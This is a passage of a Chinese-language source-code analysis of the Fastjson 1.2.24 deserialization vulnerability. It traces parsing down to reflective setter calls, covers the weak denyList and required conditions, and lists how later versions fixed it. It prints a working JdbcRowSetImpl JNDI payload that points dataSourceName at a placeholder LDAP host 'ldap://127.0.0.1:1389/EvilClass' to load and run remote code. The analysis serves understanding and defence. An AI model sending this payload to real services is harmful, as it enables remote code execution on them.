    if (fieldValueDeserilizer == null) {
        getFieldValueDeserilizer(parser.getConfig());
    }

    Type fieldType = fieldInfo.fieldType;
    if (objectType instanceof ParameterizedType) {
        ParseContext objContext = parser.getContext();
        if (objContext != null) {
            objContext.type = objectType;
        }
        fieldType = FieldInfo.getFieldType(this.clazz, objectType, fieldType);
        fieldValueDeserilizer = parser.getConfig()
            .getDeserializer(fieldType);
    }

    // 解析字段值
    Object value;
    if (fieldValueDeserilizer instanceof JavaBeanDeserializer) {
        // 嵌套对象 → 递归反序列化
        JavaBeanDeserializer javaBeanDeser =
            (JavaBeanDeserializer) fieldValueDeserilizer;
        value = javaBeanDeser.deserialze(parser, fieldType,
            fieldInfo.name, fieldInfo.parserFeatures);
    } else {
        if (this.fieldInfo.format != null
            && fieldValueDeserilizer instanceof ContextObjectDeserializer) {
            value = ((ContextObjectDeserializer) fieldValueDeserilizer)
                .deserialze(parser, fieldType, fieldInfo.name,
                    fieldInfo.format, fieldInfo.parserFeatures);
        } else {
            value = fieldValueDeserilizer.deserialze(parser, fieldType,
                fieldInfo.name);
        }
    }

    // 设置到对象
    if (parser.getResolveStatus() == DefaultJSONParser.NeedToResolve) {
        // $ref 延迟处理
        ResolveTask task = parser.getLastResolveTask();
        task.fieldDeserializer = this;
        task.ownerContext = parser.getContext();
        parser.setResolveStatus(DefaultJSONParser.NONE);
    } else {
        if (object == null) {
            fieldValues.put(fieldInfo.name, value);
        } else {
            setValue(object, value);  // ★ 反射设置！
        }
    }
}
```

### 8.4 ★ 最终触发点 — `FieldDeserializer.setValue()`（行 59-138）

```java
@SuppressWarnings({ "rawtypes", "unchecked" })
public void setValue(Object object, Object value) {
    // 原始类型不能设 null（但包装类型可以）
    if (value == null && fieldInfo.fieldClass.isPrimitive()) {
        return;
    }

    try {
        // ① 优先使用 setter 方法
        Method method = fieldInfo.method;
        if (method != null) {
            if (fieldInfo.getOnly) {
                // getOnly = true：只有 getter，没有 setter
                //   用于集合类的 "add" 语义
                //   例如 getUsers() 返回 List，没有 setUsers()
                //   直接 getUsers().addAll(value)
                if (fieldInfo.fieldClass == AtomicInteger.class) {
                    AtomicInteger atomic = (AtomicInteger) method.invoke(object);
                    if (atomic != null) {
                        atomic.set(((AtomicInteger) value).get());
                    }
                } else if (fieldInfo.fieldClass == AtomicLong.class) {
                    AtomicLong atomic = (AtomicLong) method.invoke(object);
                    if (atomic != null) {
                        atomic.set(((AtomicLong) value).get());
                    }
                } else if (fieldInfo.fieldClass == AtomicBoolean.class) {
                    AtomicBoolean atomic = (AtomicBoolean) method.invoke(object);
                    if (atomic != null) {
                        atomic.set(((AtomicBoolean) value).get());
                    }
                } else if (Map.class.isAssignableFrom(
                    method.getReturnType())) {
                    Map map = (Map) method.invoke(object);
                    if (map != null) {
                        map.putAll((Map) value);
                    }
                } else {
                    Collection collection = (Collection) method.invoke(object);
                    if (collection != null) {
                        collection.addAll((Collection) value);
                    }
                }
            } else {
                // ★★★ 正常 setter 调用 ★★★
                method.invoke(object, value);
                //
                // 第一次调用：
                //   jdbcRowSetImpl.setDataSourceName(
                //       "ldap://127.0.0.1:1389/EvilClass")
                //   → 仅设置 dataSource 属性，无副作用
                //
                // 第二次调用：
                //   jdbcRowSetImpl.setAutoCommit(true)
                //   → 内部调用 this.connect()
                //   → new InitialContext().lookup(
                //         "ldap://127.0.0.1:1389/EvilClass")
                //   → JNDI 连接攻击者 LDAP 服务器
                //   → 获取 Reference，下载恶意 .class
                //   → static{} 执行 → RCE！
            }
            return;
        } else {
            // ② 没有 setter 方法，直接设置 Field
            final Field field = fieldInfo.field;
            if (field != null) {
                field.set(object, value);
            }
        }
    } catch (Exception e) {
        throw new JSONException("set property error, "
            + fieldInfo.name, e);
    }
}
```

#### `method.invoke(object, value)` — 整条链的触发点

```
这行代码等价于（在 Java 层面）：
    object.setter(value)

对于攻击 payload：
    第一次：jdbcRowSetImpl.setDataSourceName("ldap://127.0.0.1:1389/EvilClass")
    第二次：jdbcRowSetImpl.setAutoCommit(true)
```

`setAutoCommit(true)` 的 JDK 源码：

```java
// com.sun.rowset.JdbcRowSetImpl
public void setAutoCommit(boolean autoCommit) throws SQLException {
    if (this.conn != null) {
        this.conn.setAutoCommit(autoCommit);
    } else {
        this.conn = this.connect();  // ← 触发连接！
        this.conn.setAutoCommit(autoCommit);
    }
}

private Connection connect() throws SQLException {
    if (this.conn != null) {
        return this.conn;
    }
    // 获取初始上下文
    InitialContext ctx = new InitialContext();
    // ★ 从 dataSourceName 做 JNDI lookup ★
    DataSource ds = (DataSource) ctx.lookup(getDataSourceName());
    // 对于 "ldap://127.0.0.1:1389/EvilClass"
    // ctx.lookup 会发起 LDAP 查询
    return ds.getConnection();
}
```

---

## 九、漏洞触发完整时序

```
攻击者发送的 JSON:
{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://127.0.0.1:1389/EvilClass",
    "autoCommit": true
}

═══════════════════════════════════════════════════════════
Fastjson 1.2.24 解析时序
═══════════════════════════════════════════════════════════

Step 1  ── JSON.parse(jsonString)
         │   JSON.java:127
         └─→ parse(text, DEFAULT_PARSER_FEATURE)
              JSON.java:131
              │
Step 2  ──→ new DefaultJSONParser(text, ParserConfig.getGlobalInstance(), features)
         │   DefaultJSONParser.java:159-160
         │   ├─ new JSONScanner(input, features)    // 词法分析器
         │   └─ token = JSONToken.LBRACE            // 预读到 {
         │
Step 3  ──→ parser.parse()
         │   DefaultJSONParser.java:1292
         │   switch(token) → case LBRACE:
         │   ├─ new JSONObject()
         │   └─ parseObject(object, null)
         │        DefaultJSONParser.java:205
         │        │
         │        ┌─ 主循环 (for(;;)) ────────────┐
         │        │                                │
Step 4   │  第1轮 │ scanSymbol → "@type"            │
         │        │ scanSymbol → "com.sun.rowset.JdbcRowSetImpl"
         │        │                                │
         │        │ ★ TypeUtils.loadClass(         │
         │        │     "com.sun.rowset.JdbcRowSetImpl")
         │        │    TypeUtils.java:995          │
         │        │   ├─ mappings.get() → miss     │
         │        │   ├─ classLoader.loadClass()   │
         │        │   └─ Class.forName()           │
         │        │      → JdbcRowSetImpl.class ✓  │
         │        │                                │
         │        │ ★ config.getDeserializer(clazz)│
         │        │    ParserConfig.java:305       │
         │        │   ├─ derializers.get() → miss  │
         │        │   ├─ denyList 检查              │
         │        │   │  "com.sun..." 不匹配        │
         │        │   │  "java.lang.Thread" → ✓    │
         │        │   ├─ 非 enum/数组/集合/Map      │
         │        │   └─ createJavaBeanDeserializer │
         │        │      → JavaBeanDeserializer    │
         │        │                                │
         │        │ ★ deserializer.deserialze(      │
         │        │     this, clazz, null)          │
         │        │    JavaBeanDeserializer.java:183│
         │        │    │                            │
Step 5   │        │   ├─ createInstance()           │
         │        │   │  constructor.newInstance()  │
         │        │   │  → new JdbcRowSetImpl()     │
         │        │   │  (dataSourceName=null,      │
         │        │   │   autoCommit=false)         │
         │        │   │                             │
Step 6   │        │   ├─ 解析 "dataSourceName"      │
         │        │   │  scanFieldString            │
         │        │   │  → "ldap://127.0.0.1:1389/ │
         │        │   │           EvilClass"        │
         │        │   │  setValue(object, value)    │
         │        │   │  → method.invoke(object,    │
         │        │   │       "ldap://...")         │
         │        │   │  → setDataSourceName(       │
         │        │   │       "ldap://...")         │
         │        │   │  (仅设置属性，未触发连接)   │
         │        │   │                             │
Step 7   │        │   ├─ 解析 "autoCommit"          │
         │        │   │  scanFieldBoolean           │
         │        │   │  → true                     │
         │        │   │  setValue(object, TRUE)     │
         │        │   │  → method.invoke(object,    │
         │        │   │       Boolean.TRUE)         │
         │        │   │  → setAutoCommit(true)      │
         │        │   │     │                       │
         │        │   │     ├─ conn == null          │
         │        │   │     └─ this.connect()       │
         │        │   │        │                    │
         │        │   │        ├─ new InitialContext│
         │        │   │        └─ ctx.lookup(       │
         │        │   │             dataSourceName) │
         │        │   │           = lookup(         │
         │        │   │             "ldap://        │
         │        │   │              127.0.0.1:1389/│
         │        │   │              EvilClass")    │
         │        │   │           │                 │
         │        │   │           → LDAP 查询       │
         │        │   │           → JNDI Reference  │
         │        │   │           → HTTP 下载 .class│
         │        │   │           → URLClassLoader  │
         │        │   │           → static{} 执行   │
         │        │   │                             │
         │        │   │           ★★★ RCE！★★★     │
         │        │   │                             │
         │        │   ├─ lexer.token() == RBRACE    │
         │        │   └─ break  (结束循环)           │
         │        │                                │
         │        └─ return object ────────────────┘
         │
         └─→ parser.handleResovleTask(value)  (无 $ref，跳过)
              parser.close()
              return value   (返回 JdbcRowSetImpl 实例)
```

---

## 十、存在的"安全机制"及其不足

### 10.1 denyList — 唯一的类名黑名单

**定义**（ParserConfig.java 行 147）：
```java
private String[] denyList = new String[] { "java.lang.Thread" };
```

**检查位置**（ParserConfig.java 行 362-367）：
```java
String className = clazz.getName();
className = className.replace('$', '.');
for (int i = 0; i < denyList.length; ++i) {
    String deny = denyList[i];
    if (className.startsWith(deny)) {  // 前缀匹配
        throw new JSONException("parser deny : " + className);
    }
}
```

**问题**：
| 问题 | 说明 |
|------|------|
| 黑名单过小 | 仅含 `java.lang.Thread`，基本等于没有 |
| 前缀匹配 | `startsWith` 方式容易被绕过（内部类 `$` 替换后匹配） |
| 无白名单 | 没有 default 拒绝机制，"不匹配即通过" |
| 静态列表 | 不能动态更新，无法应对新发现的利用链 |
| 系统属性扩展 | `fastjson.parser.deny` 系统属性可追加，但需要运维主动配置 |

### 10.2 `Feature.DisableSpecialKeyDetect`

- **检查位置**：`DefaultJSONParser.java` 行 320
- 如果启用该 Feature，`@type` 和 `$ref` 处理被跳过
- 默认值：**关闭**（未在 DEFAULT_PARSER_FEATURE 中设置）
- 缺点：需要开发者主动开启，但文档中未强调安全重要性

### 10.3 `JSON.parseObject(String, Class)` 的类型锁定

当用户指定了目标类型（如 `User.class`）时，解析走的是不同的路径：
- `parseObject(Type, fieldName)` (行 615-645) 直接获取该类型的 `ObjectDeserializer` 并调用 `deserialze`
- 不会进入 `parseObject(Map, fieldName)` 的 `@type` 检测分支
- 这就是为什么 `JSON.parseObject(jsonData, User.class)` 是安全的——类型被锁定了
- 但 `JSON.parse(jsonData)` **不指定类型**，就会走危险路径

---

## 十一、漏洞根因总结

从代码层面，Fastjson 1.2.24 的反序列化漏洞由以下五个设计缺陷共同导致：

| 层级 | 文件 | 行号 | 缺陷 | 严重程度 |
|------|------|------|------|----------|
| **入口** | `JSON.java` | 85 | `DEFAULT_TYPE_KEY = "@type"` 硬编码，且默认启用 | 中 |
| **解析** | `DefaultJSONParser.java` | 320-368 | 遇到 `@type` 时无条件执行 `loadClass()` + `deserialze()` | **严重** |
| **类加载** | `TypeUtils.java` | 995-1048 | `loadClass()` 无任何白名单检查，直接用 `Class.forName()` | **严重** |
| **安全** | `ParserConfig.java` | 147,362 | `denyList` 仅含 `java.lang.Thread`，形同虚设 | **严重** |
| **触发** | `FieldDeserializer.java` | 96 | `method.invoke(object, value)` 无条件反射调用所有 setter | 中 |

### 攻击前提条件（三个都需满足）

1. 目标应用使用 `JSON.parse()`（无类型参数版本）处理外部可控输入
2. 目标 classpath 中存在可利用类（`JdbcRowSetImpl` 是 JDK 自带类，始终存在）
3. 目标 JDK < 8u191，或 JDK ≥ 8u191 但设置了 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`

### 如何用代码中的方法判断当前是否受影响

在 `JSON.java` 中可以看到，解析流程的关键分叉在：
- **安全路径**：`JSON.parseObject(json, User.class)` → 第 242 行 → 固定类型，不触发 `@type`
- **危险路径**：`JSON.parse(json)` → 第 127 行 → 无固定类型，`@type` 生效

开发者可以通过以下方式检查自己的代码：
```bash
grep -rn "JSON.parse(" --include="*.java"
grep -rn "JSON.parseObject(" --include="*.java"
```
如果 `JSON.parse()` 的参数来自外部输入（HTTP request body、消息队列等），且没有后续的类型检查，则受该漏洞影响。

---

## 十二、后续版本修复对照

| 版本 | 修复措施 | 对应代码变更 |
|------|----------|-------------|
| **1.2.25** | 添加 `autoTypeSupport` 开关，默认关闭 | `ParserConfig.autoTypeSupport = false` |
| **1.2.25** | 添加 `acceptList` 白名单机制 | `ParserConfig.addAccept()` |
| **1.2.42** | 扩展 denyList，添加更多已知危险类 | `ParserConfig.denyList` 扩充 |
| **1.2.68** | 引入 `SafeMode`，完全禁用 autoType | `ParserConfig.setSafeMode(true)` |
| **1.2.83** | 持续扩展黑白名单，增强安全性 | 多个 denyList/acceptList 更新 |

从代码演进可以看出，1.2.24 的 `autoType` 功能设计初衷是为了支持多态反序列化（如接口/抽象类的子类型还原），但过于开放。后续版本的核心思路是"默认关闭 + 白名单制 + 完善黑名单"，逐步收紧 autoType 的使用范围。